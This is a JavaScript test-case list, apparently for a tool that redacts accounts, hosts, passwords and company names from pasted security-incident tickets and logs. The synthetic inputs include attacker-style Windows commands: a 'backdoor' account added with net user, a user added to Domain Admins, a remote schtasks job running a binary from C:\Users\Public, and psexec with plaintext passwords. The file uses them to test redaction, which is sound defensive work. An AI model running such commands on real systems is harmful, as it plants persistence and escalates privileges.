  { name: 'R7 review: a role code alone as the first label is not split, the word stays in prose',
    input: 'app.fabrikam.local failed. The app was restarted. Open the app.\nsql.fabrikam.local and the sql query\ndc.fabrikam.local, db.fabrikam.local, web.config.local',
    keep: ['The app was restarted. Open the app.', ' and the sql query'], mustNot: [/HOST_\d+/] },
  { name: 'R7 review: a server whose domain folds into a NetBIOS token restores exactly', roundTrip: true,
    input: 'CORP\\jbrenner on srv042.corp.local', gone: ['srv042', 'jbrenner'], must: [/ on HOST_\d+\.DOMAIN_\d+$/] },
  { name: 'R7 review: servers under different internal endings of one org restore exactly', roundTrip: true,
    input: 'srv01.fabrikam.intranet\nsrv02.fabrikam.priv\nsrv03.fabrikam.dmz\nws07.fabrikam.home\npc12.fabrikam.localdomain',
    gone: ['srv01', 'srv02', 'srv03', 'ws07', 'pc12'], must: [/^(?:HOST_\d+\.DOMAIN_\d+\n){4}HOST_\d+\.DOMAIN_\d+$/] },
  { name: 'R7 review: header bar with a short or protected org before the mailbox restores', roundTrip: true,
    input: 'Requester\nitops-NWDE\nNWitops-NWDEOpen Incident #123456\nSOCitops-NWDEPending Incident #123457',
    gone: ['itops'], keep: ['Open Incident #123456', 'Pending Incident #123457'] },
  { name: 'R7 review: a requester made of everyday words is no account', exact: true,
    input: 'Requester\nend-user\nThe end-user clicked the link. Notify the end-user.\nRequester\nfollow-up\nPlease follow-up with the user.\nRequester\nservice-desk\nThe service-desk queue is long.' },
  { name: 'R7 review: job titles and places on the new label lines are not people',
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nFabrikam - Chief Executive (Northwind-Riverside)\nFabrikam - Hong Kong (Northwind-Asia)\nFabrikam - Northwind Germany - Chief Executive\nFabrikam - Hong KongCopy as close note\njbrenner | Domain Admin - Chief Executive\nThe Chief Executive met the team in Hong Kong.',
    // R11 (1.14.9): Hong Kong is a city of the list, so it is GEO; the title stays and nothing is a person.
    keep: ['The Chief Executive met the team in '], mustNot: [/NAME_\d+/] },
  { name: 'R7 review: the reversed form of a name whose first name is a word does not eat prose',
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nFabrikam - Northwind Germany - Will Turner\nTurner will reply tomorrow.',
    gone: ['Will Turner'], keep: ['\nTurner will reply tomorrow.'], mustNot: [/NAME_\d+ reply/] },
  { name: 'R7 review: a support tier in the subgroup field is not a brand', exact: true,
    input: 'Subgroup Delivery\nSOC_Tier2\nEscalated to Tier2 for review. The tier2 analysts agreed.' },
  { name: 'R7 review: a subgroup is not replaced inside a domain name',
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nDomain: northwindgermany-support.com', must: [/\nDomain: DOMAIN_\d+$/],
    check: (out, rows) => rows.some(r => r.key === 'support.com') ? 'a stray support.com mapping' : '' },
  { name: 'R7 review: title words are never swallowed into the company of a signature',
    input: 'Cordialement,\nPetra Lindqvist\nResponsable informatique Tailspin SAS\n\nCordialement,\nKarim Haddad\nDirecteur des systèmes d\'information Tailspin\n\nMit freundlichen Grüßen\nLukas Brenner\nSystemadministrator Northwind GmbH\n\nde Tailspin confirme, von Northwind bestätigt.',
    gone: ['Tailspin', 'Northwind'], keep: ['\nResponsable informatique ORG_', '\nDirecteur des systèmes d\'information ORG_', '\nSystemadministrator ORG_'] },
  { name: 'R7 review: a weak-position host with a digit keeps high confidence; accounts in that position stay',
    input: '2026-11-07T10:01:00Z\tcmd.exe\t' + R7_EXPLORER + '\tfin-lt-07\t192.0.2.41\n2026-11-07T10:02:00Z\tcmd.exe\t' + R7_EXPLORER + '\thr-lt-08\t192.0.2.42\n2026-11-07T10:03:00Z\tcmd.exe\t' + R7_EXPLORER + '\tsvc-backup\t192.0.2.43\n2026-11-07T10:04:00Z\tcmd.exe\t' + R7_EXPLORER + '\tadm-ops\t192.0.2.44\nThe svc-backup account ran it.',
    gone: ['fin-lt-07', 'hr-lt-08'], keep: ['\tsvc-backup\t', '\tadm-ops\t', 'The svc-backup account ran it.'], reviewNot: ['fin-lt-07', 'hr-lt-08'] },
  { name: 'R7 review: a subgroup with a hyphen after the parent restores', roundTrip: true,
    input: 'Ticket subgroup: Fabrikam-NorthwindGermany\nTicket subgroup: Fabrikam-Northwind-Germany\nNorthwind confirmed.', gone: ['Fabrikam', 'Northwind'] },
  { name: 'R7 review: a brand of two glued words restores without a space', roundTrip: true,
    input: 'Ticket subgroup: Fabrikam_NorthwindTradersGermany\nNorthwindTraders confirmed.', gone: ['Fabrikam', 'NorthwindTraders'] },
  { name: 'R7 review: a subgroup in capitals, and one spaced after a known org',
    input: 'Customer: Fabrikam\nTicket subgroup: FABRIKAM_NORTHWINDGERMANY\nSubgroup: Fabrikam Tailspin Germany\nNorthwind and Tailspin confirmed.', gone: ['Fabrikam', 'Northwind', 'Tailspin'],
    keep: ['GERMANY\n', ' Germany\n'] },
  { name: 'R7 review: "Org-First Last" with no spaces around the dash, after a known org', roundTrip: true,
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nRequester\nFabrikam-Karim Haddad (Northwind-Riverside)', gone: ['Karim', 'Haddad'] },
  { name: 'R7 review: a name after a role in prose, after a labelled account, with three words',
    input: 'Source user: jbrenner | Domain Admin - Lukas Brenner\nThe account jbrenner | Domain Admin - Lukas Brenner logged on to the server.\nCORP\\akeller | Global Admin - Anna Maria Keller.\nhjones | Helpdesk Operator - Hanna Jones (privileged)',
    gone: ['Lukas Brenner', 'Anna Maria Keller', 'Hanna Jones'] },
  { name: 'R7 review: Requester: and Author: prefixes, an en dash, a country as the site',
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nRequester: Fabrikam - Karim Haddad (Northwind-Riverside)\nAuthor: Fabrikam - Northwind Germany - Lukas Brönner\nFabrikam – Petra Lindqvist (Northwind-Germany)\nGermany office',
    gone: ['Karim', 'Haddad', 'Riverside', 'Lukas', 'Brönner', 'Petra', 'Lindqvist'], keep: ['\nGermany office'], must: [/\((ORG_\d+)-Germany\)\n/] },
  // Round 2 showed that a Runner button cannot vouch for an org nothing else names (any capitalised pair became a person):
  // the org must be known, as on the Runner page, where the customer is named.
  { name: 'R7 review: the Runner line with the org known, and surnames with an inner capital',
    input: 'Customer: Fabrikam\nFabrikam - Petra LindqvistCopy as close note\nFabrikam - Sean McDonaldCopy as close note\nAuthor: Fabrikam - Lena DeVriesCopy',
    gone: ['Petra', 'Lindqvist', 'Sean', 'McDonald', 'Lena', 'DeVries'] },
  { name: 'R7 review: Hebrew and German titles before the company',
    input: 'בברכה,\nKarim Haddad\nמנהל מערכות Northwind\n\nMit freundlichen Grüßen\nLukas Brenner\nTeamleiter Netzwerk Northwind',
    gone: ['Northwind'], keep: ['\nמנהל מערכות ORG_', '\nTeamleiter Netzwerk ORG_'] },
  { name: 'R7 review: a greeting confirms a person, so the surname alone goes too',
    input: 'Customer: Fabrikam\nFabrikam - Petra LindqvistCopy as close note\nHi Petra,\nPetra will check. Lindqvist agreed.', gone: ['Petra', 'Lindqvist'] },
  { name: 'R7 review: a mailbox requester with its address, and the header bar in a later paste',
    pre: ['Requester\nitops-NWDE <itops-nwde@fabrikam.example>\nTo: itops-NWDE'], input: 'FABitops-NWDEOpen Incident #123456\nTo: itops-NWDE',
    must: [/^ORG_\d+(USER_\d+)Open Incident #123456\nTo: \1$/] },
  { name: 'R7 review: NetBIOS domain labels', input: 'NetBiosDomain: FABRIKAM\nNetBIOS Domain Name: CONTOSO', gone: ['FABRIKAM', 'CONTOSO'] },
  { name: 'R7 review: Endpoint, Machine and Device columns of tables that are not hosts', exact: true,
    input: 'Endpoint\tMethod\tStatus\ntoken-endpoint\tPOST\t200\nuser-info\tGET\t200\nThe user-info call failed.\n\nMachine\tRole\nfront-desk\tkiosk\nThe front-desk team is in the warehouse.\n\nDevice\tCount\nmobile-phone\t3\nSign-ins from mobile-phone are blocked.' },
  // ---- Found by the independent review, round 2 (on the fixed build), each failing on that build ----
  { name: 'R7 review 2: an explicit account field wins over the lost-line-break rule',
    input: 'User: account.reset\nAccountName: user.reset\nCORP\\user.reset\nreset the affected user account.reset their credentials',
    gone: ['User: account.reset', 'user.reset'], must: [/^User: (USER_\d+)\n/] },
  { name: 'R7 review 2: a refused learned value never rewrites prose in its own spelling', exact: true,
    input: 'NetBiosDomain: SUPPORT\nThe support team replied. Support ended.' },
  { name: 'R7 review 2: a requester that is a department word is no account', exact: true,
    input: 'Requester\nhelpdesk\nTo: helpdesk\nThe helpdesk replied.' },
  { name: 'R7 review 2: a Runner line alone with an unknown org takes no everyday pair', exact: true,
    input: 'Fabrikam - Summer SaleCopy as close note\nThe summer sale ends today.\nFabrikam - Rose GardenCopy as close note\nThe rose garden is closed.' },
  { name: 'R7 review 2: places outside the first list are not people',
    // R11 (1.14.9): Santa Clara is a city of the list (GEO); it is still never a person.
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nFabrikam - Santa Clara (Northwind-Riverside)\nSanta Clara office', mustNot: [/NAME_\d+/], must: [/\nGEO_\d+ office$/] },
  { name: 'R7 review 2: one ORG token for a company in a French signature',
    input: 'Tailspin a reçu une alerte.\nCordialement,\nÉlodie\nÉlodie Lefèvre\nResponsable informatique Tailspin SAS\nLe service de Tailspin confirme.',
    must: [/^(ORG_\d+) a reçu une alerte\.\n[\s\S]*\nResponsable informatique \1 SAS\nLe service de \1 confirme\.$/] },
  { name: 'R7 review 2: German and Hebrew department words stay out of the company',
    input: 'Mit freundlichen Grüßen\nLukas Brenner\nLeiterin IT-Sicherheit Northwind\nNorthwind confirmed.\n\nבברכה,\nKarim Haddad\nראש צוות IT Northwind',
    must: [/\nLeiterin IT-Sicherheit (ORG_\d+)\n\1 confirmed\.\n[\s\S]*\nראש צוות IT \1$/] },
  { name: 'R7 review 2: a glued brand is not replaced in its spaced spelling in prose, and restores', roundTrip: true,
    input: 'Ticket subgroup: Fabrikam_RedMeadow\nThe cows were in the red meadow.', gone: ['Fabrikam', 'RedMeadow'], keep: ['The cows were in the red meadow.'] },
  { name: 'R7 review 2: a three-word name after a role: first and last name together are the person',
    input: 'akeller | Domain Admin - Anna Maria Keller\nAnna Keller called.', gone: ['Keller', 'Maria'], mustNot: [/NAME_\d+ Keller/] },
  { name: 'R7 review 2: a surname with an inner capital restores as written', roundTrip: true,
    input: 'Display name: Sean McDonald', gone: ['McDonald'] },
  { name: 'R7 review 2: Endpoint and Device columns of API and browser tables with an IP column', exact: true,
    input: 'Endpoint\tClient IP\tStatus\nuser-info\t192.0.2.40\t200\ntoken-refresh\t192.0.2.41\t200\nThe user-info call failed.\n\nDevice\tIP\tBrowser\nmobile-phone\t192.0.2.42\tSafari\ntablet-app\t192.0.2.43\tChrome' },
  { name: 'R7 review 2: dashes, three-word and particle names, apostrophes and Mac on label lines',
    input: 'Customer: Fabrikam\njbrenner | Domain Admin — Lukas Brenner\nFabrikam – Karim Haddad (Northwind–Riverside)\nRequester\nFabrikam - Anna Maria Keller (Fabrikam-Riverside)\nFabrikam - Aoife O\'BrienCopy as close note\nTo: Fabrikam - Ian MacLeod, Fabrikam - Marco D\'Angelo, Fabrikam - Anna van der Berg',
    gone: ['Lukas Brenner', 'Karim', 'Haddad', 'Riverside', 'Anna Maria Keller', 'Maria', 'Aoife', "O'Brien", 'MacLeod', "D'Angelo", 'van der Berg'] },
  { name: 'R7 review 2: a brand with digits before the country',
    input: 'Ticket subgroup: Fabrikam_Northwind24Germany\nNorthwind24 confirmed.', gone: ['Fabrikam', 'Northwind24'], must: [/^Ticket subgroup: (ORG_\d+)_(ORG_\d+)Germany\n\2 confirmed\.$/] },
  { name: 'R7 review 2: weak position next to an IP with a port',
    input: '2026-11-07T10:01:00Z\tcmd.exe\t' + R7_EXPLORER + '\tmkt-laptop\t192.0.2.40:443\n2026-11-07T10:02:00Z\tcmd.exe\t' + R7_EXPLORER + '\thr-desk\t192.0.2.41:443',
    gone: ['mkt-laptop', 'hr-desk'] },
];

// Release R10 (1.14.7, 7 Nov 2026): rule breaks and command lines (docs/ROADMAP.md R10). All values are synthetic.
// The secret check: every listed value is in the mapping under a one-way SECRET token (docs/RULES.md rule 3).
const oneWay = (...vals) => (out, rows) => { const bad = vals.filter(v => { const r = rows.find(x => x.key === v.toLowerCase()); return !r || !/^SECRET_\d+$/.test(r.token) || r.category !== 'Secret / Credential'; }); return bad.length ? 'not one-way SECRET: ' + bad.join(', ') : ''; };
const R10_PUBLIC_LINK = 'https://docs.google.com/forms/d/e/1FAIpQLSdZq3vXk9Lm2Pn8Rt5Wy7Ab4Cd6Ef8Gh0Jk2Lm4Np6Qr8StUv/viewform';
const R10_CEF = '<134>Nov 07 10:01:02 fw01 CEF:0|Acme|FW|1.0|100|Traffic|3|src=192.0.2.41 dst=203.0.113.9 spt=50211 dpt=443 suser=WOODG\\arjunw shost=LAPTOP-CJQK9HS dhost=docs.google.com act=deny';
const R10_TRAVEL = 'Margie TravelMargie Travel - Fiona FriedmanPending Incident #248979\nRequester\nMargie Travel - Fiona Friedman (Margie Travel-Rotterdam)\nTo: Margie Travel - Fiona Friedman, Margie Travel - SOC';
const R10 = [
  // R10.1 Passwords one-way: net user, schtasks /p and /rp, ConvertTo-SecureString, -Password and its kin, psexec -p
  { name: 'R10.1 net user <account> <password>: a one-way SECRET, the account USER', input: 'net user jroe Spring2025? /domain',
    gone: ['Spring2025', 'jroe'], must: [/^net user USER_\d+ SECRET_\d+ \/domain$/], check: oneWay('Spring2025?') },
  { name: 'R10.1 net user with a quoted account and a password with no digit before /add', input: 'net user "jane.roe" HunterPass /add\nnet1 user adm-roe Xq7Rt2Lp9Wz4',
    gone: ['HunterPass', 'Xq7Rt2Lp9Wz4', 'jane.roe', 'adm-roe'], check: oneWay('HunterPass', 'Xq7Rt2Lp9Wz4') },
  { name: 'R10.1 schtasks /p and /rp are one-way; the task name stays', input: 'schtasks /create /s ws-mkt-41 /u CONTOSO\\adm-roe /p Autumn2024? /ru CONTOSO\\svc-task /rp Q9wErT5yUi /tn "Update" /tr C:\\Users\\Public\\update.exe',
    gone: ['Autumn2024', 'Q9wErT5yUi', 'adm-roe', 'svc-task', 'ws-mkt-41'], keep: [' /tn "Update" /tr C:\\Users\\Public\\update.exe'], check: oneWay('Autumn2024?', 'Q9wErT5yUi') },
  { name: 'R10.1 a PSCredential built with ConvertTo-SecureString', input: '$cred = New-Object System.Management.Automation.PSCredential("CONTOSO\\jroe", (ConvertTo-SecureString "Spring2025?" -AsPlainText -Force))',
    gone: ['Spring2025', 'jroe'], must: [/\(ConvertTo-SecureString "SECRET_\d+" -AsPlainText -Force\)\)$/], check: oneWay('Spring2025?') },
  { name: 'R10.1 Set-ADAccountPassword -NewPassword (ConvertTo-SecureString …): the password goes, the account too',
    input: 'Set-ADAccountPassword -Identity jroe -NewPassword (ConvertTo-SecureString "Xq7Rt2Lp9Wz4" -AsPlainText -Force)',
    gone: ['Xq7Rt2Lp9Wz4', 'jroe'], must: [/^Set-ADAccountPassword -Identity USER_\d+ -NewPassword \(ConvertTo-SecureString "SECRET_\d+" -AsPlainText -Force\)$/], check: oneWay('Xq7Rt2Lp9Wz4') },
  { name: 'R10.1 -AccountPassword with -String, a password ending in $ (never a machine account), -String after the switches',
    input: 'New-ADUser -Name jroe -AccountPassword (ConvertTo-SecureString -String "aunpAtbh3C8$" -AsPlainText -Force)\n$s = ConvertTo-SecureString -AsPlainText -Force -String \'Winter2024!\'',
    gone: ['aunpAtbh3C8', 'Winter2024'], mustNot: [/HOST_\d+/], check: oneWay('aunpAtbh3C8$', 'Winter2024!') },
  { name: 'R10.1 -Password, -NewPassword and -OldPassword with a quoted, a bare and a colon value',
    input: 'Connect-Tool -User svc-roe -Password \'Xq7Rt2Lp9Wz4\'\nSet-LocalUser -Name jroe -Password:Q9wErT5yUi\nChange-Pw -OldPassword Autumn2024? -NewPassword "Spring2025?"',
    gone: ['Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024', 'Spring2025'], check: oneWay('Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024?', 'Spring2025?') },
  { name: 'R10.1 psexec -p: a plain value and one ending in $ are one-way', input: 'psexec.exe \\\\DESKTOP-9AZ8X9J -u CONTOSO\\aashkenazi -p VMFwz3M7fEsY$ cmd.exe\npsexec \\\\ws-fin-07 -u jroe -p Xq7Rt2Lp9Wz4 cmd',
    gone: ['VMFwz3M7fEsY', 'Xq7Rt2Lp9Wz4', 'aashkenazi', 'jroe'], mustNot: [/HOST_\d+\$/], check: oneWay('VMFwz3M7fEsY$', 'Xq7Rt2Lp9Wz4') },
  { name: 'R10.1 what is not a password stays: switches, variables, a prompt, ports, prose', exact: true,
    input: 'Set-ADUser -Identity $user -PasswordNeverExpires $true -ChangePasswordAtLogon $true\nNew-LocalUser -Name $n -Password $secure\nSet-ADAccountPassword -Identity $u -NewPassword (Read-Host -AsSecureString)\nnet user /domain\nssh -p 2222 192.0.2.10\ndocker run -p 8080:80 nginx\nRun the net user command to list the accounts.' },
  // R10.2 Accounts and domains in commands
  { name: 'R10.2 -Identity: USER, the same token as the account elsewhere; cmdlet, switches and the server stay',
    input: 'User: jane.roe\nGet-ADUser -Identity jane.roe -Server dc1.contoso.local -Properties *', gone: ['jane.roe'],
    must: [/^User: (USER_\d+)\nGet-ADUser -Identity \1 -Server HOST_\d+\.DOMAIN_\d+ -Properties \*$/] },
  { name: 'R10.2 -SamAccountName and -UserPrincipalName, quoted and bare', input: 'New-ADUser -Name "Jane Roe" -SamAccountName jroe -UserPrincipalName "jroe@contoso.example"\nSet-ADUser -Identity \'jroe\' -Enabled $false',
    gone: ['jroe'], must: [/-SamAccountName (USER_\d+) -UserPrincipalName "USER_\d+"\nSet-ADUser -Identity '\1' -Enabled \$false$/] },
  { name: 'R10.2 -Filter and -LDAPFilter on SamAccountName, with -eq, -like and a wildcard', input: 'Get-ADUser -Filter "SamAccountName -eq \'yukil\'" | Disable-ADAccount\nGet-ADUser -Filter {SamAccountName -like "yukil*"}\nGet-ADUser -LDAPFilter "(sAMAccountName=yukil)"',
    gone: ['yukil'], must: [/^Get-ADUser -Filter "SamAccountName -eq '(USER_\d+)'" \| Disable-ADAccount\nGet-ADUser -Filter \{SamAccountName -like "\1\*"\}\nGet-ADUser -LDAPFilter "\(sAMAccountName=\1\)"$/] },
  { name: 'R10.2 net user <name> /domain, alone on its line, and net group or localgroup members', input: 'net user jroe /domain\nnet user asmith\nnet localgroup administrators svc-roe /add\nnet group "Domain Admins" jdoe99 /add /domain',
    gone: ['jroe', 'asmith', 'svc-roe', 'jdoe99'], keep: ['net localgroup administrators ', 'net group "Domain Admins" '] },
  { name: 'R10.2 psexec -u DOMAIN\\user after a UNC target: DOMAIN and USER tokens; the target host too', input: 'psexec.exe \\\\LAPTOP-38EX7KE -u DPPHA\\jurgent -p ei9cxb6rWJ% cmd.exe\npsexec \\\\ws-fin-07 -u CONTOSO\\jroe cmd',
    gone: ['DPPHA', 'jurgent', 'CONTOSO', 'jroe', 'ws-fin-07'], must: [/^psexec\.exe \\\\HOST_\d+ -u DOMAIN_\d+\\USER_\d+ -p SECRET_\d+ cmd\.exe\npsexec \\\\HOST_\d+ -u DOMAIN_\d+\\USER_\d+ cmd$/] },
  { name: 'R10.2 psexec -u and schtasks /u with a bare account', input: 'psexec \\\\ws-fin-07 -u jroe -p Xq7Rt2Lp9Wz4 cmd\nschtasks /query /s ws-fin-07 /u jroe /p Xq7Rt2Lp9Wz4', gone: ['jroe'],
    must: [/-u (USER_\d+) -p (SECRET_\d+) cmd\nschtasks \/query \/s HOST_\d+ \/u \1 \/p \2$/] },
  { name: 'R10.2 -Identity of a computer is HOST; of a group stays; -Members are USER', input: 'Get-ADComputer -Identity WS-FIN-07\nAdd-ADGroupMember -Identity "Domain Admins" -Members jroe,asmith\nGet-ADGroupMember -Identity Administrators',
    gone: ['WS-FIN-07', 'jroe', 'asmith'], keep: ['Add-ADGroupMember -Identity "Domain Admins" -Members ', '\nGet-ADGroupMember -Identity Administrators'], must: [/^Get-ADComputer -Identity HOST_\d+\n/, /-Members USER_\d+,USER_\d+\n/] },
  { name: 'R10.2 the positional -Identity: Get-ADUser jroe, Get-ADComputer WS-FIN-07', input: 'Get-ADUser jroe -Properties *\nGet-ADComputer WS-FIN-07 | Remove-ADComputer\nSearch-ADAccount -LockedOut',
    gone: ['jroe', 'WS-FIN-07'], must: [/^Get-ADUser USER_\d+ -Properties \*\nGet-ADComputer HOST_\d+ \| Remove-ADComputer\nSearch-ADAccount -LockedOut$/] },
  { name: 'R10.2 another tool\'s -u before -p: a port map is no password, a plain word no account', exact: true,
    input: 'docker run -u app -p 8080:80 nginx\ndocker run -u 1000 -p 8443:443/tcp nginx\nThe app was restarted.' },
  { name: 'R10.2 what is not an account stays: variables, sub-expressions, DNs, cmdlets in prose', exact: true,
    input: 'Get-ADUser -Identity $user\nGet-ADUser -Identity (Get-ADUser -Filter *)\nGet-ADUser -Identity "CN=Service,OU=Users,DC=corp"\nUse Get-ADUser with -Identity to look an account up.' },
  // R10.3 DOMAIN\user in key=value and CEF lines
  { name: 'R10.3 suser=DOMAIN\\user in CEF: DOMAIN_01\\USER_01, the same USER as the account alone', input: R10_CEF + '\nUser: arjunw',
    gone: ['WOODG', 'arjunw'], must: [/ suser=DOMAIN_\d+\\(USER_\d+) shost=HOST_\d+ [\s\S]*\nUser: \1$/] },
  { name: 'R10.3 user= and duser= with DOMAIN\\user', input: 'action=logon user=CORP\\jdoe99 src=192.0.2.7\nduser=CORP\\asmith outcome=success', gone: ['CORP', 'jdoe99', 'asmith'],
    must: [/^action=logon user=(DOMAIN_\d+)\\USER_\d+ src=192\.0\.2\.7\nduser=\1\\USER_\d+ outcome=success$/] },
  { name: 'R10.3 with domain\\user off, the value is still one USER token (no leak)', input: 'suser=WOODG\\arjunw act=deny', opts: { optDomainUser: false },
    gone: ['WOODG', 'arjunw'] },
  // R10.4 MAC letter case
  // R13 (1.15.1): one MAC written two ways is one MAC token (one device for the AI), so only a MAC written one way restores as written.
  { name: 'R10.4 a MAC in capitals restores as written', roundTrip: true, input: 'MAC address: 61:F3:93:04:70:62\nmac=000C29ABCDEF', gone: ['61:F3', '000C29ABCDEF'] },
  { name: 'R10.4 the same MAC bare and in Cisco dots: one token since R13 (it restores as its first spelling)', input: 'MAC address: 61:F3:93:04:70:62\nmac=000C29ABCDEF\nCisco: 000C.29AB.CDEF', gone: ['61:F3', '000C29ABCDEF', '000C.29AB'],
    must: [/^MAC address: (MAC_\d+)\nmac=(MAC_\d+)\nCisco: \2$/] },
  { name: 'R10.4 the same MAC in both cases keeps one token', input: 'MAC 61:F3:93:04:70:62 and 61:f3:93:04:70:62, dash 61-F3-93-04-70-62', must: [/^MAC (MAC_\d+) and \1, dash MAC_\d+$/] },
  // R10.5 The space after a one-way token
  { name: 'R10.5 a card keeps the space and the dash after it', input: 'card 4296 7894 9656 3654 exp 12/29\ncard 4111-1111-1111-1111 - exp 01/30\ncard 4111111111111111 exp',
    must: [/^card CARD_\d+ exp 12\/29\ncard CARD_\d+ - exp 01\/30\ncard CARD_\d+ exp$/] },
  { name: 'R10.5 an IBAN never takes a word in capitals after it', input: 'IBAN BE71 0961 2345 6769 EUR transfer\nIBAN DE89 3704 0044 0532 0130 00 BANK\nIBAN GB29NWBK60161331926819 USD',
    must: [/^IBAN IBAN_\d+ EUR transfer\nIBAN IBAN_\d+ BANK\nIBAN IBAN_\d+ USD$/] },
  { name: 'R10.5 SSN and Israeli ID keep the text after them', input: 'SSN 123-45-6789 exp\nת"ז 000000018 exp', must: [/^SSN SSN_\d+ exp\nת"ז SSN_\d+ exp$/] },
  // R10.6 Alert titles
  { name: 'R10.6 an organization read as a person gives no single word away: alert titles stay', input: R10_TRAVEL + '\nRelated alerts\n#123456\nAtypical travel\nImpossible travel activity',
    gone: ['Margie Travel', 'Fiona', 'Friedman'], keep: ['\nAtypical travel\nImpossible travel activity'] },
  { name: 'R10.6 the alert titles in the next paste of the case', pre: [R10_TRAVEL], input: 'Alert: Atypical travel\nIncident: Impossible travel activity (High)', exact: true },
  { name: 'R10.6 a saved map of 1.14.6 with the org\'s word as a person variant changes nothing', exact: true,
    poison: [['margie travel', 'ORG'], ['travel', 'NAME', 'Person Name (variant)', 'ORG_01'], ['margie', 'NAME', 'Person Name (variant)', 'ORG_01']],
    input: 'Alert: Atypical travel\nImpossible travel activity' },
  // R10.7 Public domains in host fields (decision of 7 Nov 2026: rule 9 wins)
  { name: 'R10.7 dhost=<public domain> stays readable; the attacker host and the customer\'s host do not', input: R10_CEF + '\nshost=mail-auth-portal.net dhost=login.microsoftonline.com\nHost Name: github.com',
    keep: ['dhost=docs.google.com act=deny', 'dhost=login.microsoftonline.com', 'Host Name: github.com'], gone: ['LAPTOP-CJQK9HS', 'mail-auth-portal'] },
  { name: 'R10.7 a public link in the next paste stays whole', pre: [R10_CEF], input: 'URL: ' + R10_PUBLIC_LINK, exact: true },
  { name: 'R10.7 a tenant host in a host field is still a HOST token', input: 'dhost=contoso.sharepoint.com act=allow\ndhost=fabrikambackups.s3.amazonaws.com', gone: ['contoso', 'fabrikambackups'] },
  { name: 'R10.7 a saved map with a public domain as a HOST changes nothing', exact: true, poison: [['docs.google.com', 'HOST']],
    input: 'URL: ' + R10_PUBLIC_LINK + '\ndhost=docs.google.com' },
  // ---- Found by the independent review before shipping, each failing on the first build ----
  { name: 'R10 review: prose after a password or account switch stays, in this paste and the next', exact: true,
    pre: ['Microsoft recommends using -Password with a SecureString parameter.\nUse -Password or -Credential. The -NewPassword parameter is required. Pass -AccountPassword as a SecureString.\nReset with -NewPassword then force a change.\nPsExec -p is the password flag.\nThe schtasks /p flag sets the password; /ru sets the user.\nschtasks /ru specifies the run-as account and /rp its password.\nRun psexec with -u and -p to set the account.'],
    input: 'The user signed in with MFA from a trusted device.\nEscalated to T2 to review, done with care; then it sets the flag as its owner.' },
  { name: 'R10 review: shell punctuation after net user is no password; the account still goes', input: 'net user jroe | findstr /i "active"\nnet user jroe > C:\\Temp\\u.txt\nnet user jroe & whoami\nnet user jroe 2>&1\nmysql -u root -p < dump.sql\nTom & Jerry, if a < b | c > d',
    gone: ['jroe'], keep: [' | findstr /i "active"', ' > C:\\Temp\\u.txt', ' & whoami', ' 2>&1', '-p < dump.sql', '\nTom & Jerry, if a < b | c > d'], mustNot: [/SECRET_\d+/] },
  { name: 'R10 review: a later -p on a psexec line (another command, a PID, a port) is no password',
    input: 'psexec seen on srv01; also ssh -p 443 198.51.100.7\nCEF:0|V|P|1|1|x|3|dpt=443 spt=51000\nport 443 open\npsexec \\\\srv01 -s procdump.exe -accepteula -ma -p 668 C:\\dumps\npsexec was seen. Separately, ssh -p 2222 was used.',
    keep: ['; also ssh -p 443 198.51.100.7\nCEF:0|V|P|1|1|x|3|dpt=443 spt=51000\nport 443 open\n', ' -s procdump.exe -accepteula -ma -p 668 C:\\dumps\npsexec was seen. Separately, ssh -p 2222 was used.'], mustNot: [/SECRET_\d+/] },
  { name: 'R10 review: mysql -u … -p <database> and a docker port range are no passwords', exact: true,
    input: 'mysql -u root -p customers_db\nmysql -u root -p wordpress\nThe wordpress site was defaced; wordpress plugins outdated.\ndocker run -u root -p 8000-8010:8000-8010 img' },
  { name: 'R10 review: prose around -UserPrincipalName, -Identity, Get-ADComputer and net user is no account', exact: true,
    input: 'The -UserPrincipalName parameter must be unique.\nGet-ADUser -Identity parameter accepts a name.\nSet the parameter to true.\nThe Get-ADUser cmdlet with -Identity parameter returns one user.\nThe Get-ADComputer output is attached.\nThe output looks fine.\nRun net user to check.\nPlease check.\n- net user (local accounts)\nDisabled check and (local accounts)' },
  { name: 'R10 review: placeholders and everyday words are no passwords', exact: true,
    input: 'ConvertTo-SecureString \'password\' -AsPlainText -Force\nPassword: is a label; the password field.\nnet user [username] [password] /add\nSet-LocalUser -Name x1 -NewPassword Monday\nMonday morning' },
  { name: 'R10 review: a word that is protected is no password; the account still goes', input: 'net user jroe user /add', must: [/^net user USER_\d+ user \/add$/] },
  { name: 'R10 review: a full stop or a comma after an account or a password stays outside the token', roundTrip: true,
    input: 'We ran net user jroe.\nAccount Name: jroe\nLater: Get-ADUser -Identity jroe\nDisable-ADAccount -Identity jroe.\njroe. was disabled; jroe is gone',
    must: [/\nDisable-ADAccount -Identity (USER_\d+)\.\n\1\. was disabled; \1 is gone$/] },
  { name: 'R10 review: punctuation after a password stays', input: 'psexec -u jroe -p Xq7Rt2Lp9Wz4, then cmd\nnet user asmith Q9wErT5yUi.', must: [/^psexec -u USER_\d+ -p SECRET_\d+, then cmd\nnet user USER_\d+ SECRET_\d+\.$/] },
  { name: 'R10 review: a password equal to the account is the account (USER), not a one-way secret', roundTrip: true,
    input: 'net user backdoor backdoor /add\nAccountName: backdoor\nLogon Type 10 by backdoor', must: [/^net user (USER_\d+) \1 \/add\nAccountName: \1\nLogon Type 10 by \1$/] },
  { name: 'R10 review: a customer name under a public suffix in a host field is still a HOST', input: 'Customer: Contoso\ndhost=contoso.mail.protection.outlook.com\nHost Name: contoso-backup.storage.googleapis.com\nDevice Name: contoso.github.com',
    gone: ['contoso'] },
  { name: 'R10 review: a service host in a host field stays readable, with a port too; its link in the next paste stays whole',
    pre: ['dhost=security.microsoft.com\ndhost=portal.azure.com\ndhost=slack.com\ndhost=s3.amazonaws.com\ndhost=docs.google.com:443'],
    input: 'dhost=security.microsoft.com\ndhost=docs.google.com:443\nhttps://security.microsoft.com/incidents/48213?tid=11111111-aaaa-4bbb-8ccc-000000000001',
    must: [/^dhost=security\.microsoft\.com\ndhost=docs\.google\.com:443\nhttps:\/\/security\.microsoft\.com\/incidents\/ID_REF_\d+\?tid=GUID_\d+$/] },
